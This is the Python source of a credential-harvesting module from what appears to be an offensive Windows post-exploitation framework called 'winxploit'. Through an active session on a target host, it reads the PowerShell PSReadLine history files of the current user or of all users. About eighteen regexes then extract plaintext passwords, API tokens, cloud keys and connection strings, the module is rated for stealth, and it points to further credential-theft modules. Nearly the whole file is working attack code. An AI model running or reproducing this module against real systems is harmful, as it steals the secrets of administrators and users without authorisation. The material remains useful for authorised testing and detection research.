"""
winxploit.modules.credential.file.ps_history - PowerShell History Reader
==========================================================================

Reads PowerShell ``ConsoleHost_history.txt`` files to search for
commands containing credentials, tokens, passwords, and other secrets.

**Mechanism**: PowerShell 5.0+ (with PSReadLine module) automatically
logs all console commands to a per-user history file at:

    ``%APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\
    ConsoleHost_history.txt``

This history persists across sessions and is never automatically
cleaned.  Administrators frequently type sensitive information directly
into the console, including:

  - Plaintext passwords in ``-Credential``, ``-Password``, and
    ``ConvertTo-SecureString`` commands
  - API keys and tokens in REST API calls
  - Connection strings with embedded credentials
  - ``net user`` and ``runas`` commands
  - ``Invoke-Command`` with inline credentials
  - SQL connection commands

The module reads history files for all accessible user profiles (if
running elevated) or the current user's history, then applies regex
patterns to identify lines containing potential secrets.

Affected OS: Windows 10+, Windows Server 2016+ (with PSReadLine).

MITRE ATT&CK: T1552.003 (Unsecured Credentials: Bash History)
               -- Note: T1552.003 covers shell history generically,
               including PowerShell history on Windows.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# PowerShell history file location (relative to user profile)
# ---------------------------------------------------------------------------

_PS_HISTORY_RELPATH = (
    r"AppData\Roaming\Microsoft\Windows\PowerShell"
    r"\PSReadLine\ConsoleHost_history.txt"
)

# Alternative ISE history location
_PS_ISE_HISTORY_RELPATH = (
    r"AppData\Roaming\Microsoft\Windows\PowerShell"
    r"\PSReadLine\Windows PowerShell ISE Host_history.txt"
)

# Regex patterns for detecting credentials in PowerShell commands
# Each pattern has a name and the compiled regex
_CREDENTIAL_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    (
        "ConvertTo-SecureString",
        re.compile(
            r"ConvertTo-SecureString\s+['\"]?([^'\"|\s]+)['\"]?\s+"
            r"(?:-AsPlainText|-AsPl)",
            re.IGNORECASE,
        ),
    ),
    (
        "-Password parameter",
        re.compile(
            r"-Password\s+['\"]?([^'\"|\s]+)['\"]?",
            re.IGNORECASE,
        ),
    ),
    (
        "-Credential (inline)",
        re.compile(
            r"-Credential\s+(?:(?:New-Object\s+)?System\.Management\."
            r"Automation\.PSCredential|['\"])([^'\"]+)['\"]?",
            re.IGNORECASE,
        ),
    ),
    (
        "net user command",
        re.compile(
            r"net\s+user\s+(\S+)\s+(\S+)",
            re.IGNORECASE,
        ),
    ),
    (
        "runas command",
        re.compile(
            r"runas\s+/user:(\S+)\s",
            re.IGNORECASE,
        ),
    ),
    (
        "Invoke-Command -Credential",
        re.compile(
            r"Invoke-Command\s+.*-Credential\s+(\S+)",
            re.IGNORECASE,
        ),
    ),
    (
        "Enter-PSSession -Credential",
        re.compile(
            r"Enter-PSSession\s+.*-Credential\s+(\S+)",
            re.IGNORECASE,
        ),
    ),
    (
        "SQL connection string",
        re.compile(
            r"(?:connection\s*string|Server\s*=).*(?:password|pwd)\s*=\s*"
            r"([^;'\"]+)",
            re.IGNORECASE,
        ),
    ),
    (
        "Set-ItemProperty password",
        re.compile(
            r"Set-ItemProperty\s+.*(?:password|secret|key)\s+['\"]?("
            r"[^'\";\s]+)['\"]?",
            re.IGNORECASE,
        ),
    ),
    (
        "Invoke-RestMethod with token",
        re.compile(
            r"(?:Invoke-RestMethod|Invoke-WebRequest|curl|wget)\s+.*"
            r"(?:Authorization|Bearer|Token|Api-?Key)[:\s]+['\"]?("
            r"[^'\";\s]+)['\"]?",
            re.IGNORECASE,
        ),
    ),
    (
        "PSCredential constructor",
        re.compile(
            r"PSCredential\s*\(\s*['\"]([^'\"]+)['\"]\s*,",
            re.IGNORECASE,
        ),
    ),
    (
        "cmdkey command",
        re.compile(
            r"cmdkey\s+/(?:add|generic):(\S+)\s+/user:(\S+)\s+/pass:(\S+)",
            re.IGNORECASE,
        ),
    ),
    (
        "New-SmbMapping password",
        re.compile(
            r"New-SmbMapping\s+.*-Password\s+['\"]?([^'\";\s]+)['\"]?",
            re.IGNORECASE,
        ),
    ),
    (
        "WinRM with credentials",
        re.compile(
            r"(?:winrs|Enter-PSSession)\s+.*-(?:u|user(?:name)?)\s+(\S+)\s+"
            r".*-(?:p|pass(?:word)?)\s+(\S+)",
            re.IGNORECASE,
        ),
    ),
    (
        "AWS credentials",
        re.compile(
            r"(?:AWS_SECRET_ACCESS_KEY|aws_secret|SecretKey)\s*[=:]\s*"
            r"['\"]?([A-Za-z0-9/+=]{20,})['\"]?",
            re.IGNORECASE,
        ),
    ),
    (
        "Azure/AD credentials",
        re.compile(
            r"(?:Connect-AzAccount|Connect-AzureAD|Login-AzAccount)\s+.*"
            r"-(?:Credential|Password)\s+(\S+)",
            re.IGNORECASE,
        ),
    ),
    (
        "SSH with password",
        re.compile(
            r"(?:ssh|scp|sftp)\s+.*(?:-p\s+|:)(\S+)@",
            re.IGNORECASE,
        ),
    ),
    (
        "Git credentials",
        re.compile(
            r"https?://([^:]+):([^@]+)@",
            re.IGNORECASE,
        ),
    ),
]


class PSHistoryModule(BaseModule):
    """Read PowerShell ConsoleHost_history.txt for credential artifacts.

    Searches for PowerShell command history files across user profiles
    and applies regex pattern matching to identify lines containing
    passwords, tokens, API keys, and other sensitive information.

    The module operates in two modes:
    1. **Current user** (default) -- reads only the current user's
       history file.
    2. **All users** (ALL_USERS=true) -- enumerates all user profiles
       and reads each user's history file (requires elevated privileges).

    Each suspicious line is categorized by the type of credential
    pattern matched and presented with surrounding context.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/file/ps_history"
    description = (
        "Read PowerShell ConsoleHost_history.txt files and search for "
        "passwords, tokens, connection strings, and credential artifacts"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/003/",
        "https://0xdf.gitlab.io/2018/11/08/powershell-history-file.html",
        "https://docs.microsoft.com/en-us/powershell/module/psreadline/"
        "about/about_psreadline",
    ]
    mitre_attack = ["T1552.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.STEALTH
    opsec_artifacts = [
        "File system read of PowerShell history files (extremely low noise)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="ALL_USERS",
            description=(
                "Read history files for all user profiles "
                "(requires elevated privileges)"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="MAX_LINES",
            description=(
                "Maximum number of history lines to process per user "
                "(0 = unlimited)"
            ),
            option_type=OptionType.INTEGER,
            required=False,
            default=0,
        )
        self.register_option(
            name="CONTEXT_LINES",
            description="Number of context lines to show around each match",
            option_type=OptionType.INTEGER,
            required=False,
            default=2,
        )
        self.register_option(
            name="INCLUDE_ISE",
            description="Also search PowerShell ISE history files",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if PowerShell history files exist and are readable.

        Verifies the presence of PSReadLine history files for the
        current user or all users.
        """
        try:
            # Check current user's history
            stdout, _, rc = await self._exec(
                session,
                'if exist "%APPDATA%\\Microsoft\\Windows\\PowerShell\\'
                'PSReadLine\\ConsoleHost_history.txt" echo FOUND',
            )

            if rc == 0 and "FOUND" in (stdout or ""):
                # Get file size
                stdout_size, _, _ = await self._exec(
                    session,
                    'for %I in ("%APPDATA%\\Microsoft\\Windows\\PowerShell\\'
                    'PSReadLine\\ConsoleHost_history.txt") do @echo %~zI',
                )
                size = "unknown"
                if stdout_size and stdout_size.strip().isdigit():
                    size = f"{int(stdout_size.strip()):,} bytes"

                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        f"PowerShell history file exists ({size}). "
                        "May contain credential artifacts."
                    ),
                )

            return CheckResult.not_vulnerable(
                details=(
                    "No PowerShell history file found for current user. "
                    "PSReadLine may not be installed or history is disabled."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Read and analyze PowerShell history files for credentials.

        Workflow:
            1. Determine which user profiles to examine.
            2. Read history file(s) from target.
            3. Apply credential pattern matching.
            4. Report findings with context.

        Returns:
            ModuleResult with identified credential patterns.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] PowerShell History Analyzer - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            all_users = self.get_option("ALL_USERS")
            include_ise = self.get_option("INCLUDE_ISE")
            context_lines = self.get_option("CONTEXT_LINES") or 2
            max_lines = self.get_option("MAX_LINES") or 0

            # Enumerate history file paths
            history_files = await self._find_history_files(
                session, all_users, include_ise, output_lines,
            )

            output_lines.append(
                f"[*] Found {len(history_files)} history file(s) to examine"
            )

            all_findings: list[dict[str, Any]] = []

            for hf_info in history_files:
                hf_path = hf_info["path"]
                hf_user = hf_info["username"]

                output_lines.append(f"\n[*] Reading history for: {hf_user}")
                output_lines.append(f"    File: {hf_path}")

                # Read the history file (sanitize path)
                try:
                    safe_path = sanitize_command_arg(hf_path)
                except ValueError:
                    output_lines.append(f"    [-] Unsafe file path: {hf_path}")
                    continue
                stdout, _, rc = await self._exec(
                    session, f'type "{safe_path}" 2>nul',
                )
                if rc != 0 or not stdout:
                    output_lines.append("    [-] Unable to read file")
                    continue

                lines = stdout.splitlines()
                total_lines = len(lines)
                if max_lines > 0:
                    lines = lines[-max_lines:]

                output_lines.append(
                    f"    Total lines: {total_lines}"
                    + (f" (processing last {max_lines})" if max_lines else "")
                )

                # Search for credential patterns
                findings = self._search_history(
                    lines, hf_user, hf_path, context_lines,
                )
                all_findings.extend(findings)

                if findings:
                    output_lines.append(
                        f"    [+] Found {len(findings)} suspicious line(s)"
                    )
                    for finding in findings:
                        output_lines.append("")
                        output_lines.append(
                            f"    Pattern: {finding['pattern_name']}"
                        )
                        output_lines.append(
                            f"    Line {finding['line_number']}: "
                            f"{finding['line']}"
                        )
                        if finding.get("context_before"):
                            for ctx in finding["context_before"]:
                                output_lines.append(f"      | {ctx}")
                        output_lines.append(
                            f"      >>> {finding['line']}"
                        )
                        if finding.get("context_after"):
                            for ctx in finding["context_after"]:
                                output_lines.append(f"      | {ctx}")

                        # Extract credential if possible
                        if finding.get("extracted_value"):
                            credentials.append(
                                CredentialInfo(
                                    cred_type="plaintext",
                                    domain=".",
                                    username=finding.get(
                                        "extracted_username", hf_user,
                                    ),
                                    value=finding["extracted_value"],
                                    source=(
                                        f"PS History ({hf_user}): "
                                        f"{finding['pattern_name']}"
                                    ),
                                )
                            )
                else:
                    output_lines.append(
                        "    [-] No credential patterns detected"
                    )

            # Summary
            structured["history_files"] = len(history_files)
            structured["total_findings"] = len(all_findings)
            structured["credentials_extracted"] = len(credentials)
            structured["findings"] = [
                {
                    "user": f["username"],
                    "pattern": f["pattern_name"],
                    "line": f["line_number"],
                }
                for f in all_findings
            ]

            output_lines.append("")
            output_lines.append("=" * 55)
            output_lines.append("  POWERSHELL HISTORY ANALYSIS RESULTS")
            output_lines.append("=" * 55)
            output_lines.append(
                f"  History files examined:  {len(history_files)}"
            )
            output_lines.append(
                f"  Suspicious lines:       {len(all_findings)}"
            )
            output_lines.append(
                f"  Credentials extracted:  {len(credentials)}"
            )
            output_lines.append("=" * 55)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.003"],
                next_recommended=[
                    "credential/file/browser_creds",
                    "credential/registry/putty",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"PS history analysis failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads files."""
        return True

    # ======================================================================
    # History file discovery
    # ======================================================================

    async def _find_history_files(
        self,
        session: Any,
        all_users: bool,
        include_ise: bool,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Locate PowerShell history files on the target.

        Args:
            session:     Active session.
            all_users:   If True, enumerate all user profiles.
            include_ise: If True, also look for ISE history.
            output_lines: Output accumulator.

        Returns:
            List of history file info dicts with ``path`` and ``username``.
        """
        history_files: list[dict[str, str]] = []

        if all_users:
            # Enumerate user profiles
            stdout, _, rc = await self._exec(
                session, 'dir /b /ad "C:\\Users\\" 2>nul',
            )
            if rc == 0 and stdout:
                profiles = [
                    p.strip() for p in stdout.splitlines()
                    if p.strip() and p.strip().lower() not in (
                        "public", "default", "default user", "all users",
                    )
                ]

                for profile in profiles:
                    try:
                        sanitize_command_arg(profile)
                    except ValueError:
                        logger.warning("Skipping profile with unsafe name: %r", profile)
                        continue
                    # Standard PSReadLine history
                    hist_path = f"C:\\Users\\{profile}\\{_PS_HISTORY_RELPATH}"
                    stdout_chk, _, rc_chk = await self._exec(
                        session, f'if exist "{hist_path}" echo FOUND',
                    )
                    if rc_chk == 0 and "FOUND" in (stdout_chk or ""):
                        history_files.append({
                            "path": hist_path,
                            "username": profile,
                            "type": "ConsoleHost",
                        })

                    # ISE history
                    if include_ise:
                        ise_path = (
                            f"C:\\Users\\{profile}\\"
                            f"{_PS_ISE_HISTORY_RELPATH}"
                        )
                        stdout_ise, _, rc_ise = await self._exec(
                            session, f'if exist "{ise_path}" echo FOUND',
                        )
                        if rc_ise == 0 and "FOUND" in (stdout_ise or ""):
                            history_files.append({
                                "path": ise_path,
                                "username": profile,
                                "type": "ISE",
                            })
        else:
            # Current user only
            stdout, _, rc = await self._exec(session, "whoami")
            username = stdout.strip().split("\\")[-1] if stdout else "current"

            # Use %APPDATA% for current user
            hist_path = (
                "%APPDATA%\\Microsoft\\Windows\\PowerShell"
                "\\PSReadLine\\ConsoleHost_history.txt"
            )
            stdout_chk, _, rc_chk = await self._exec(
                session, f'if exist "{hist_path}" echo FOUND',
            )
            if rc_chk == 0 and "FOUND" in (stdout_chk or ""):
                # Resolve the actual path
                stdout_resolve, _, _ = await self._exec(
                    session, f'echo {hist_path}',
                )
                resolved_path = (stdout_resolve or hist_path).strip()
                history_files.append({
                    "path": resolved_path,
                    "username": username,
                    "type": "ConsoleHost",
                })

            if include_ise:
                ise_path = (
                    "%APPDATA%\\Microsoft\\Windows\\PowerShell"
                    "\\PSReadLine\\Windows PowerShell ISE Host_history.txt"
                )
                stdout_ise, _, rc_ise = await self._exec(
                    session, f'if exist "{ise_path}" echo FOUND',
                )
                if rc_ise == 0 and "FOUND" in (stdout_ise or ""):
                    stdout_resolve, _, _ = await self._exec(
                        session, f'echo {ise_path}',
                    )
                    resolved_path = (stdout_resolve or ise_path).strip()
                    history_files.append({
                        "path": resolved_path,
                        "username": username,
                        "type": "ISE",
                    })

        return history_files

    # ======================================================================
    # Pattern matching
    # ======================================================================

    @staticmethod
    def _search_history(
        lines: list[str],
        username: str,
        file_path: str,
        context_lines: int,
    ) -> list[dict[str, Any]]:
        """Search history lines for credential patterns.

        Applies all defined credential regex patterns against each line
        and collects matches with surrounding context.

        Args:
            lines:         History file lines.
            username:      Owning user's name.
            file_path:     Source file path.
            context_lines: Number of context lines around matches.

        Returns:
            List of finding dictionaries.
        """
        findings: list[dict[str, Any]] = []
        seen_lines: set[int] = set()

        for line_idx, line in enumerate(lines):
            stripped = line.strip()
            if not stripped or stripped.startswith("#"):
                continue

            for pattern_name, pattern in _CREDENTIAL_PATTERNS:
                match = pattern.search(stripped)
                if match and line_idx not in seen_lines:
                    seen_lines.add(line_idx)

                    # Gather context
                    ctx_before = [
                        lines[i].strip()
                        for i in range(
                            max(0, line_idx - context_lines), line_idx,
                        )
                        if lines[i].strip()
                    ]
                    ctx_after = [
                        lines[i].strip()
                        for i in range(
                            line_idx + 1,
                            min(len(lines), line_idx + 1 + context_lines),
                        )
                        if lines[i].strip()
                    ]

                    # Extract matched value
                    extracted_value = ""
                    extracted_username = username
                    if match.lastindex:
                        extracted_value = match.group(1)
                        if match.lastindex >= 2:
                            # Patterns like "net user" with user + pass
                            extracted_username = match.group(1)
                            extracted_value = match.group(2)

                    findings.append({
                        "pattern_name": pattern_name,
                        "line_number": line_idx + 1,
                        "line": stripped,
                        "context_before": ctx_before,
                        "context_after": ctx_after,
                        "username": username,
                        "file_path": file_path,
                        "extracted_value": extracted_value,
                        "extracted_username": extracted_username,
                    })

                    # Only match once per line (break inner loop)
                    break

        return findings

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
